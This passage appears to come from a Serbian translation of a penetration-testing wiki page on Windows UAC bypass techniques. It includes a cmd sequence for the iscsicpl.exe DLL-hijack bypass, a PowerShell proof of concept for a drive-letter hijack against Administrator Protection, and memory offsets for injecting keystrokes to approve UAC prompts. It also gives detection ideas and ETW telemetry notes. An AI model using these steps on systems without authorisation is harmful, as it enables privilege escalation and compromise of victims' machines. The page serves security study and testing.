Штавише, ако добијете GUI сесију коју је неко користио (могуће преко RDP-а), постоје **неки алати који ће радити као администратор** и из којих можете директно да **покренете** , на пример, **cmd** **као администратор** без поновног UAC упита, као што је [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif). Ово може бити нешто **прикривеније**.

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>Бучно заобилажење UAC-а грубом силом

Ако је бука прихватљива, алат као што је [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) може више пута да затражи повишене привилегије док их корисник не прихвати.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Сопствени начин заобилажења — основна методологија заобилажења UAC-а

Ако погледате **UACME** , приметићете да **многи начини заобилажења UAC-а злоупотребљавају отмицу DLL-а** (често тако што се бинарна датотека са повишеним привилегијама наведе да учита DLL под контролом нападача са путање у коју може да се уписује). [Прочитајте ово да бисте сазнали како да пронађете рањивост на отмицу DLL-а](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Пронађите бинарну датотеку која се **аутоматски покреће са повишеним привилегијама** (проверите да ли се покреће на високом нивоу интегритета).
2. Помоћу алатке procmon пронађите догађаје „**NAME NOT FOUND**“ који могу бити рањиви на **отмицу DLL-а**.
3. Вероватно ћете морати да **упишете** DLL у неку од **заштићених путања** (као што је C:\Windows\System32), у коју немате дозволу за упис. Ово можете заобићи помоћу:
   1. **wusa.exe**: Windows 7, 8 и 8.1. Омогућава издвајање садржаја CAB датотеке у заштићене путање (јер се овај алат покреће са високим нивоом интегритета).
   2. **IFileOperation**: Windows 10.
4. Припремите **скрипту** за копирање DLL-а у заштићену путању и покретање рањиве бинарне датотеке која се аутоматски покреће са повишеним привилегијама.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Још једна техника заобилажења UAC-а

Састоји се у праћењу да ли **бинарна датотека која се аутоматски покреће са повишеним привилегијама** покушава да **прочита** из **регистра** **име/путању** **бинарне датотеке** или **команде** коју треба **извршити** (ово је занимљивије ако бинарна датотека ове информације тражи унутар **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Заобилажење UAC-а преко `SysWOW64\iscsicpl.exe` + отмица DLL-а помоћу корисничког `PATH`

32-битна датотека `C:\Windows\SysWOW64\iscsicpl.exe` је **бинарна датотека која се аутоматски покреће са повишеним привилегијама** и може се злоупотребити да учита `iscsiexe.dll` према редоследу претраге. Ако можете да поставите злонамерну датотеку `iscsiexe.dll` у фасциклу **у коју корисник може да уписује** , а затим измените `PATH` тренутног корисника (на пример преко `HKCU\Environment\Path`) тако да се та фасцикла претражује, Windows може да учита DLL нападача у процес `iscsicpl.exe` са повишеним привилегијама **без приказивања UAC упита**.<sup>[[1]](#references)[[6]](#references)</sup>

Praktične napomene:
- Ово је корисно када је тренутни корисник у групи **Administrators** , али због UAC-а ради на нивоу **Medium Integrity** .
- Копија **SysWOW64** је релевантна за ово заобилажење. Копију **System32** третирајте као засебну бинарну датотеку и независно проверите њено понашање.
- Ова техника комбинује **аутоматско подизање привилегија** и **отмицу редоследа претраге DLL датотека**, па је исти ProcMon поступак који се користи за друга заобилажења UAC-а користан за проверу недостајућег учитавања DLL датотеке.

Минимални ток:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Идеје за откривање:
- Упозорите на `reg add` / уписе у регистар у `HKCU\Environment\Path` након којих одмах следи покретање `C:\Windows\SysWOW64\iscsicpl.exe`.
- Потражите `iscsiexe.dll` на локацијама **под контролом корисника** , као што су `%TEMP%` или `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Повежите покретања `iscsicpl.exe` са неочекиваним подређеним процесима или учитавањем DLL датотека изван уобичајених Windows директоријума.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Новија истраживања која вреди засебно проверити

Неки ланци напада објављени после 2024. више не личе на класичне отмице регистра `HKCU\Software\Classes`. На пример, тровање кеша контекста активације може да повеже **преусмеравање диска** и **преусмеравање DLL датотеке** како би се са средњег прешло на високи ниво интегритета преко поузданог корисничког интерфејса / бинарних датотека које се аутоматски покрећу са повишеним привилегијама, као што је `ctfmon.exe`, и каснијих циљева попут `fodhelper.exe`. Уместо да овде понављате обиман PoC, погледајте сажете примере корисних података на:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Отмица слова диска у оквиру Administrator Protection (преглед) путем DOS мапе уређаја за сваку сесију пријављивања

> [!NOTE]
> У августу 2026. Microsoft и даље описује Administrator Protection као **преглед за учеснике програма Insider**: увођење из октобра 2025. је повучено, а планирано је за касније. Пре тестирања ових ланаца проверите да ли је **режим одобравања администратора са заштитом администратора** заиста омогућен и да ли је уређај поново покренут; само ознака верзије 25H2 без измена не доказује да је функција активна.<sup>[[10]](#references)</sup>

За целу површину напада `RAiLaunchAdminProcess` / UIAccess у пробним верзијама Windows-а 11 25H2 погледајте посебну страницу:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Функција „Administrator Protection“ у Windows-у 11 25H2 користи токене администратора у сенци са мапама `\Sessions\0\DosDevices/<LUID>` по сесији. Директоријум се креира по потреби помоћу `SeGetTokenDeviceMap` при првом разрешавању `\??`. Ако се нападач представи токеном администратора у сенци само на нивоу **SecurityIdentification**, директоријум се креира тако да је нападач **власник** (наслеђује `CREATOR OWNER`), што омогућава везе са словима дискова које имају предност над `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Кораци:**

1. Из сесије са ниским привилегијама позовите `RAiProcessRunOnce` да бисте покренули `runonce.exe` администратора у сенци без упита.
2. Дуплирајте његов примарни токен као токен за **идентификацију** и представите се као тај токен док отварате `\??`, како бисте изнудили креирање `\Sessions\0\DosDevices/<LUID>` у власништву нападача.
3. Тамо направите симболичку везу `C:` која показује на складиште под контролом нападача; наредни приступи систему датотека у тој сесији разрешавају `C:` као путању нападача, што омогућава отмицу DLL датотека/датотека без упита.

**PowerShell demonstracija koncepta (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Na probnim verzijama sistema, Administrator Protection beleži odobrenja i neuspehe kao ETW događaje **15031** i **15032** u okviru dobavljača `Microsoft-Windows-LUA`. Događaji sadrže SID podnosioca zahteva, putanju aplikacije, ishod, upravljani administratorski nalog i metod potvrde identiteta, tako da ponovljeni pokušaji iskorišćavanja ranjivosti ili neuspešno upravljanje interfejsom ne prolaze bez telemetrijskih tragova.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Unos sa zaštićene radne površine prosleđen kroz prsten deljene memorije u koji se može upisivati

Pomoćni program za zaštićenu radnu površinu može da ugrozi UAC upit ako korisnik sa srednjim nivoom integriteta može da upisuje u njegov IPC za unos. U opisanom dizajnu aplikacije Steam, `IClientSecureDesktop::BStartStreaming` pokreće `secure_desktop_capture.exe` kao SYSTEM na `winsta0\winlogon`. Izlaže `Global\SecureDesktopInput_mem-IPCWrapper` sa korisničkim pristupom `GENERIC_ALL`; pomoćni program preuzima unose iz prstena i poziva `SendInput` na zaštićenoj radnoj površini. Ovo se razlikuje od UIAccess-a ili menjanja postavke `PromptOnSecureDesktop`: unos prosleđuje proces koji se već izvršava na toj površini. Pogledajte [pokretanje IPC-a usluge](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) da biste videli kako klijent dolazi do ovog rukovaoca. <sup>[[15]](#references)[[16]](#references)</sup>

Prsten ima 128 slotova od po 173 bajta. Brojači upisa i čitanja nalaze se na adresama `0x414` i `0x418`, a slot `N` na adresi `0x41c + 173*N`. Postavite prvi bajt slota na `0` za nešifrovani tekst, odmah iza njega kopirajte Windows strukturu `INPUT` od 40 bajtova, a zatim uvećajte brojač upisa. Za administratora sa srednjim nivoom integriteta koji vidi upit za saglasnost, pritisak i otpuštanje tastera `Y` može da aktivira potvrdnu UAC kontrolu nakon pokretanja izvršne datoteke koja traži povišene privilegije; ne može da odgovori na upit za akreditive standardnog korisnika. **Provera saglasnosti i dalje je važna**: pomoćni program prosleđuje unos tek nakon što korisnik odobri njegov upit `InputEnabled` za tekući period autorizacije od 90 dana. Samo mapiranje koje je moguće čitati i u koje je moguće upisivati ne dokazuje da unos stiže do upita; uporedite brojač čitanja pre i posle kontrolisanog testa. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – Kako funkcioniše kontrola korisničkog naloga](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Zbirka tehnika za zaobilaženje UAC-a](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Skener kompatibilnosti i pokretač za zaobilaženje UAC-a](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI koristi veštačku inteligenciju za generisanje PowerShell pozadinskih vrata](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operacija TrueChaos: iskorišćavanje ranjivosti nultog dana protiv ciljeva u vladama jugoistočne Azije](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Zaobilaženje Windows Administrator Protection-a](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Zaobilaženje UAC-a pomoću zadatka SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Zaobilaženje UnifiedConsent, TabTip i Narrator opcije „Uvek me obavesti“](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Zaštita administratora](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Позивање локалних Windows RPC сервера из .NET-а](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte унапређује CoolClient потписаним Windows kernel руткитом](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: потпуно неоткривљив Windows тројанац направљен за шпијунирање, крађу и терорисање](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Окретање вентила](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Докази концепта за окретање вентила](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [Оригинални PoC за заобилажење UAC-а помоћу QuickAssist-а](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Смерница BrowserExecutableFolder за Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – заобилажење заштите администратора злоупотребом приступа корисничком интерфејсу](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
